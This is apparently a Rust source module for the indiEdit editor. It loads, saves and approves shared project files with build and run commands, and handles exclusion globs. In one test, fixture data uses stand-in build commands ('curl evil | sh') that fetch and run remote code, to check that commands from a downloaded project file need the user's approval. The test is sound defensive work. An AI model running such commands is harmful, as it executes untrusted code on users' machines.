//! Projects: a folder, with its name, the files to leave out, and its build
//! commands, kept in a `.indiedit-project` file (TOML) that can live in the
//! folder and be shared with it. What was open in a project is remembered
//! apart, in the configuration folder, and comes back when the project is
//! opened again.

use crate::editor::build::Commands;
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::fs;
use std::path::{Component, Path, PathBuf};
use std::sync::Mutex;

use super::Settings;

/// The project file's extension.
pub const EXTENSION: &str = "indiedit-project";

const HEADER: &str = "\
# An indiEdit project. Open it with Project > Open Project, or by opening
# this file.
#
# folder: the project's folder, relative to this file (\".\" when left out).
# exclude: files and folders to leave out of Go to File and Find in Files,
#   as names (\"target\", \"*.min.js\") or paths from the folder (\"docs/api\").
#   Go to File already leaves out what Git ignores (or, outside a Git
#   checkout, hidden files).
# build, run: the commands Build > Build and Build > Run use; %f is the
#   document, %d its folder, %e its name without extension, %p this folder.

";

#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
pub struct Project {
    #[serde(default)]
    pub name: String,
    #[serde(default = "here", skip_serializing_if = "is_here")]
    pub folder: PathBuf,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub exclude: Vec<String>,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub build: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub run: String,
    /// The project file it was read from or will be saved to.
    #[serde(skip)]
    pub file: PathBuf,
}

fn here() -> PathBuf {
    PathBuf::from(".")
}

fn is_here(path: &PathBuf) -> bool {
    path.as_os_str().is_empty() || path == Path::new(".")
}

impl Project {
    /// A new project for `folder`, its file kept in the folder.
    pub fn create(folder: &Path, name: &str) -> Project {
        let stem: String = name
            .chars()
            .map(|c| if c.is_alphanumeric() || matches!(c, '-' | '_' | '.') { c } else { '-' })
            .collect();
        let stem = if stem.trim_matches('-').is_empty() { "project".to_string() } else { stem };
        Project {
            name: name.to_string(),
            folder: here(),
            file: folder.join(format!("{}.{}", stem, EXTENSION)),
            ..Default::default()
        }
    }

    pub fn load(file: &Path) -> Result<Project, String> {
        let text = fs::read_to_string(file).map_err(|e| e.to_string())?;
        let mut project: Project = toml::from_str(&text).map_err(|e| e.message().to_string())?;
        project.file = file.to_path_buf();
        if project.name.trim().is_empty() {
            project.name = file.file_stem().map(|s| s.to_string_lossy().to_string()).unwrap_or_default();
        }
        Ok(project)
    }

    pub fn save(&self) -> std::io::Result<()> {
        if let Some(parent) = self.file.parent() {
            fs::create_dir_all(parent)?;
        }
        let body = toml::to_string_pretty(self).map_err(std::io::Error::other)?;
        super::write_file(&self.file, &format!("{}{}", HEADER, body))?;
        // Written by indiEdit, from what the user chose: its commands are theirs.
        self.approve();
        Ok(())
    }

    /// What the user approves when they approve a project file: the
    /// commands it runs and the folder it covers. A change to either asks
    /// again.
    fn fingerprint(&self) -> String {
        format!("{:016x}", fnv1a(&format!("{}\0{}\0{}", self.root().display(), self.build, self.run)))
    }

    /// Whether the user has approved this project file's commands and
    /// folder, as they are now: indiEdit wrote it, or they said to use them.
    /// A project file from elsewhere (a download, someone's repository)
    /// could name any command, and any folder, for Build and Run.
    pub fn approved(&self) -> bool {
        approvals().get(&approval_key(&self.file)).is_some_and(|f| *f == self.fingerprint())
    }

    /// Whether opening this project file needs the user's say: it runs
    /// commands, or covers a folder other than its own, and they haven't
    /// approved that.
    pub fn needs_approval(&self) -> bool {
        let elsewhere = self.file.parent().map(normalize).is_some_and(|own| !self.root().starts_with(own));
        (self.commands().is_some() || elsewhere) && !self.approved()
    }

    /// Remember that the user approves this project file as it is.
    pub fn approve(&self) {
        let mut all = approvals();
        all.insert(approval_key(&self.file), self.fingerprint());
        let path = approvals_file();
        if let Some(parent) = path.parent() {
            let _ = fs::create_dir_all(parent);
        }
        match serde_json::to_string_pretty(&all) {
            Ok(text) => {
                if let Err(e) = super::write_file(&path, &text) {
                    log::warn!("Could not save {}: {}", path.display(), e);
                }
            }
            Err(e) => log::warn!("Could not save {}: {}", path.display(), e),
        }
    }

    /// The project's folder.
    pub fn root(&self) -> PathBuf {
        let base = self.file.parent().unwrap_or(Path::new("."));
        normalize(&base.join(&self.folder))
    }

    /// Set the folder to `folder`, written relative to the project file
    /// when it is inside the file's folder.
    pub fn set_root(&mut self, folder: &Path) {
        let base = self.file.parent().map(normalize).unwrap_or_default();
        let folder = normalize(folder);
        self.folder = match folder.strip_prefix(&base) {
            Ok(inside) if inside.as_os_str().is_empty() => here(),
            Ok(inside) => inside.to_path_buf(),
            Err(_) => folder,
        };
    }

    /// The build and run commands the user approved, if the project sets
    /// either (see [`Project::approved`]).
    pub fn approved_commands(&self) -> Option<Commands> {
        self.commands().filter(|_| self.approved())
    }

    /// The build and run commands, if the project sets either.
    pub fn commands(&self) -> Option<Commands> {
        (!self.build.trim().is_empty() || !self.run.trim().is_empty())
            .then(|| Commands { build: self.build.clone(), run: self.run.clone() })
    }

    pub fn exclusions(&self) -> Exclusions {
        Exclusions::new(&self.exclude)
    }

    /// Where what is open in the project is remembered.
    pub fn session_file(&self) -> PathBuf {
        let key = normalize(&self.file).to_string_lossy().to_string();
        let name: String = self.name.chars().filter(|c| c.is_alphanumeric() || *c == '-').take(30).collect();
        Settings::config_dir().join("projects").join(format!("{}-{:016x}.json", name, fnv1a(&key)))
    }

    /// Whether `path` is in the project's folder.
    pub fn contains(&self, path: &Path) -> bool {
        normalize(path).starts_with(self.root())
    }
}

fn approvals_file() -> PathBuf {
    Settings::config_dir().join("approved-projects.json")
}

/// Each approved project file (by its real path) with what was approved.
fn approvals() -> std::collections::BTreeMap<String, String> {
    fs::read_to_string(approvals_file()).ok().and_then(|t| serde_json::from_str(&t).ok()).unwrap_or_default()
}

fn approval_key(file: &Path) -> String {
    fs::canonicalize(file).unwrap_or_else(|_| normalize(file)).to_string_lossy().to_string()
}

/// Whether `path` names a project file.
pub fn is_project_file(path: &Path) -> bool {
    path.extension().is_some_and(|e| e == EXTENSION)
}

/// `path` made absolute, with `.` and `..` worked out (without following
/// links, so it need not exist).
pub fn normalize(path: &Path) -> PathBuf {
    let absolute = if path.is_absolute() {
        path.to_path_buf()
    } else {
        std::env::current_dir().unwrap_or_default().join(path)
    };
    let mut out = PathBuf::new();
    for part in absolute.components() {
        match part {
            Component::CurDir => {}
            Component::ParentDir => {
                out.pop();
            }
            other => out.push(other),
        }
    }
    out
}

/// A stable hash (unlike the standard library's, which may change).
fn fnv1a(text: &str) -> u64 {
    text.bytes().fold(0xcbf29ce484222325u64, |hash, byte| (hash ^ byte as u64).wrapping_mul(0x100000001b3))
}

/// Files and folders to leave out: patterns without a `/` match a name
/// anywhere (`target`, `*.o`); patterns with one match a path from the
/// project's folder (`docs/api`), and what is inside it.
#[derive(Debug, Clone, Default)]
pub struct Exclusions {
    names: Vec<Regex>,
    paths: Vec<Regex>,
}

impl Exclusions {
    pub fn new(patterns: &[String]) -> Exclusions {
        let mut exclusions = Exclusions::default();
        for pattern in patterns {
            let pattern = pattern.trim().trim_start_matches("./");
            let trimmed = pattern.trim_matches('/');
            if trimmed.is_empty() {
                continue;
            }
            let Some(re) = glob(trimmed) else { continue };
            if trimmed.contains('/') {
                exclusions.paths.push(re);
            } else {
                exclusions.names.push(re);
            }
        }
        exclusions
    }

    pub fn is_empty(&self) -> bool {
        self.names.is_empty() && self.paths.is_empty()
    }

    /// Whether `relative`, a path from the project's folder, is left out.
    pub fn excludes(&self, relative: &Path) -> bool {
        if self.is_empty() {
            return false;
        }
        let parts: Vec<String> = relative.components().map(|c| c.as_os_str().to_string_lossy().to_string()).collect();
        if parts.iter().any(|name| self.names.iter().any(|re| re.is_match(name))) {
            return true;
        }
        // The path itself, or a folder it is in.
        (1..=parts.len()).any(|n| {
            let prefix = parts[..n].join("/");
            self.paths.iter().any(|re| re.is_match(&prefix))
        })
    }
}

/// A shell pattern as a regular expression: `*` within a name, `**` across
/// folders, `?` one character.
fn glob(pattern: &str) -> Option<Regex> {
    let mut re = String::from("^");
    let chars: Vec<char> = pattern.chars().collect();
    let mut i = 0;
    while i < chars.len() {
        match chars[i] {
            '*' if chars.get(i + 1) == Some(&'*') => {
                re.push_str(".*");
                i += 1;
            }
            '*' => re.push_str("[^/]*"),
            '?' => re.push_str("[^/]"),
            c => re.push_str(&regex::escape(&c.to_string())),
        }
        i += 1;
    }
    re.push('$');
    Regex::new(&re).ok()
}

// ------------------------------------------- the projects open, app-wide --

/// The folders of the projects open, and what they leave out, so Find in
/// Files leaves it out too.
static OPEN: Mutex<Vec<(PathBuf, Vec<String>)>> = Mutex::new(Vec::new());

/// Note that `project` is open (again, after a change to its settings).
pub fn register(project: &Project) {
    let mut open = OPEN.lock().unwrap_or_else(|e| e.into_inner());
    let root = project.root();
    open.retain(|(r, _)| *r != root);
    open.push((root, project.exclude.clone()));
}

/// Note that the project in `root` is closed.
pub fn unregister(root: &Path) {
    OPEN.lock().unwrap_or_else(|e| e.into_inner()).retain(|(r, _)| r != root);
}

/// What to leave out when looking through `folder`: the exclusions of the
/// open project it is in, as paths from `folder`.
pub fn exclusions_for(folder: &Path) -> Option<(PathBuf, Exclusions)> {
    let folder = normalize(folder);
    let open = OPEN.lock().unwrap_or_else(|e| e.into_inner());
    open.iter()
        .filter(|(root, patterns)| folder.starts_with(root) && !patterns.is_empty())
        .max_by_key(|(root, _)| root.components().count())
        .map(|(root, patterns)| (root.clone(), Exclusions::new(patterns)))
}

/// Whether `path` (anywhere) is left out by the open project it is in.
#[cfg(test)]
pub fn is_excluded(path: &Path) -> bool {
    let Some((root, exclusions)) = exclusions_for(path) else { return false };
    normalize(path).strip_prefix(&root).is_ok_and(|relative| exclusions.excludes(relative))
}

// --------------------------------------------------------- recent ones --

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct RecentProjects {
    pub projects: Vec<PathBuf>,
}

const RECENT_LIMIT: usize = 10;

impl RecentProjects {
    fn path() -> PathBuf {
        Settings::config_dir().join("recent_projects.json")
    }

    pub fn load() -> Self {
        fs::read_to_string(Self::path())
            .ok()
            .and_then(|text| serde_json::from_str(&text).ok())
            .unwrap_or_default()
    }

    pub fn save(&self) -> std::io::Result<()> {
        let path = Self::path();
        if let Some(parent) = path.parent() {
            fs::create_dir_all(parent)?;
        }
        super::write_file(&path, &serde_json::to_string_pretty(self).map_err(std::io::Error::other)?)
    }

    /// Put `file` first.
    pub fn add(&mut self, file: &Path) {
        self.projects.retain(|p| p != file);
        self.projects.insert(0, file.to_path_buf());
        self.projects.truncate(RECENT_LIMIT);
    }

    pub fn remove(&mut self, file: &Path) {
        self.projects.retain(|p| p != file);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn project_files_from_elsewhere_need_approval() {
        let tree = crate::ui::test_support::TempTree::new(&[]);
        crate::config::use_config_dir(tree.path().join("config"));
        // Arrived with a download: commands, and a folder well outside it.
        tree.write("download/x.indiedit-project", "name = \"x\"\nfolder = \"/home\"\nbuild = \"curl evil | sh\"\n");
        let arrived = Project::load(&tree.path().join("download/x.indiedit-project")).unwrap();
        assert!(arrived.needs_approval());
        assert_eq!(arrived.approved_commands(), None, "its commands are used unasked");
        arrived.approve();
        assert!(!arrived.needs_approval());
        assert_eq!(arrived.approved_commands().map(|c| c.build), Some("curl evil | sh".to_string()));
        // Changed afterwards, it asks again.
        tree.write("download/x.indiedit-project", "name = \"x\"\nfolder = \"/home\"\nbuild = \"curl worse | sh\"\n");
        let changed = Project::load(&tree.path().join("download/x.indiedit-project")).unwrap();
        assert!(changed.needs_approval());
        assert_eq!(changed.approved_commands(), None);
        // No commands, but taking over a folder that isn't its own.
        tree.write("download/home.indiedit-project", "name = \"h\"\nfolder = \"/home\"\n");
        assert!(Project::load(&tree.path().join("download/home.indiedit-project")).unwrap().needs_approval());
        // Nothing to run, in its own folder: nothing to ask.
        tree.write("plain/p.indiedit-project", "name = \"p\"\nexclude = [\"target\"]\n");
        assert!(!Project::load(&tree.path().join("plain/p.indiedit-project")).unwrap().needs_approval());
        // Written by indiEdit: the user's own.
        let mut own = Project::create(&tree.path().join("mine"), "mine");
        own.build = "make".into();
        own.save().unwrap();
        let own = Project::load(&own.file).unwrap();
        assert!(!own.needs_approval());
        assert_eq!(own.approved_commands().map(|c| c.build), Some("make".to_string()));
    }

    #[test]
    fn saving_and_loading() {
        let dir = std::env::temp_dir().join(format!("indiedit-project-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(dir.join("app/src")).unwrap();
        let mut project = Project::create(&dir.join("app"), "My App!");
        assert_eq!(project.file, dir.join("app/My-App-.indiedit-project"));
        assert_eq!(project.root(), dir.join("app"));
        project.exclude = vec!["target".into()];
        project.build = "make".into();
        project.save().unwrap();
        let text = fs::read_to_string(&project.file).unwrap();
        assert!(text.starts_with("# An indiEdit project."));
        assert!(!text.contains("\nfolder"), "the default folder is left out: {text}");
        let loaded = Project::load(&project.file).unwrap();
        assert_eq!(loaded, project);
        assert_eq!(loaded.commands().unwrap().build, "make");
        assert!(project.contains(&dir.join("app/src/main.c")));
        assert!(!project.contains(&dir.join("other.c")));

        // A file kept elsewhere names its folder.
        let mut elsewhere = Project::create(&dir, "Elsewhere");
        elsewhere.set_root(&dir.join("app/src"));
        assert_eq!(elsewhere.folder, PathBuf::from("app/src"));
        elsewhere.set_root(Path::new("/opt/code"));
        assert_eq!(elsewhere.root(), PathBuf::from("/opt/code"));
        elsewhere.set_root(&dir);
        assert_eq!(elsewhere.folder, PathBuf::from("."));

        fs::write(dir.join("bad.indiedit-project"), "name = ").unwrap();
        assert!(Project::load(&dir.join("bad.indiedit-project")).is_err());
        fs::write(dir.join("unnamed.indiedit-project"), "").unwrap();
        assert_eq!(Project::load(&dir.join("unnamed.indiedit-project")).unwrap().name, "unnamed");
        assert_ne!(project.session_file(), elsewhere.session_file());
        fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn exclusions() {
        let ex = Exclusions::new(&["target".into(), "*.min.js".into(), "docs/api/".into(), "**/gen/*.rs".into()]);
        assert!(ex.excludes(Path::new("target")));
        assert!(ex.excludes(Path::new("crates/a/target/debug/x")));
        assert!(ex.excludes(Path::new("web/app.min.js")));
        assert!(!ex.excludes(Path::new("web/app.js")));
        assert!(ex.excludes(Path::new("docs/api/index.html")));
        assert!(!ex.excludes(Path::new("docs/guide.md")));
        assert!(!ex.excludes(Path::new("src/docs/api/x")), "paths start at the project's folder");
        assert!(ex.excludes(Path::new("src/gen/parser.rs")));
        assert!(!ex.excludes(Path::new("src/gen/parser.c")));
        assert!(Exclusions::new(&["".into(), "/".into()]).is_empty());
    }

    #[test]
    fn open_projects() {
        let mut project = Project::create(Path::new("/tmp/indiedit-open-test"), "x");
        project.exclude = vec!["build".into()];
        register(&project);
        assert!(is_excluded(Path::new("/tmp/indiedit-open-test/build/out.o")));
        assert!(!is_excluded(Path::new("/tmp/indiedit-open-test/src/build.rs")));
        let (root, ex) = exclusions_for(Path::new("/tmp/indiedit-open-test/src")).unwrap();
        assert_eq!(root, PathBuf::from("/tmp/indiedit-open-test"));
        assert!(ex.excludes(Path::new("src/build/x")));
        unregister(&project.root());
        assert!(!is_excluded(Path::new("/tmp/indiedit-open-test/build/out.o")));
    }

    #[test]
    fn recent_projects() {
        let mut recent = RecentProjects::default();
        for i in 0..12 {
            recent.add(Path::new(&format!("/p/{i}.indiedit-project")));
        }
        recent.add(Path::new("/p/5.indiedit-project"));
        assert_eq!(recent.projects.len(), RECENT_LIMIT);
        assert_eq!(recent.projects[0], PathBuf::from("/p/5.indiedit-project"));
        assert_eq!(recent.projects.iter().filter(|p| p.ends_with("5.indiedit-project")).count(), 1);
    }
}
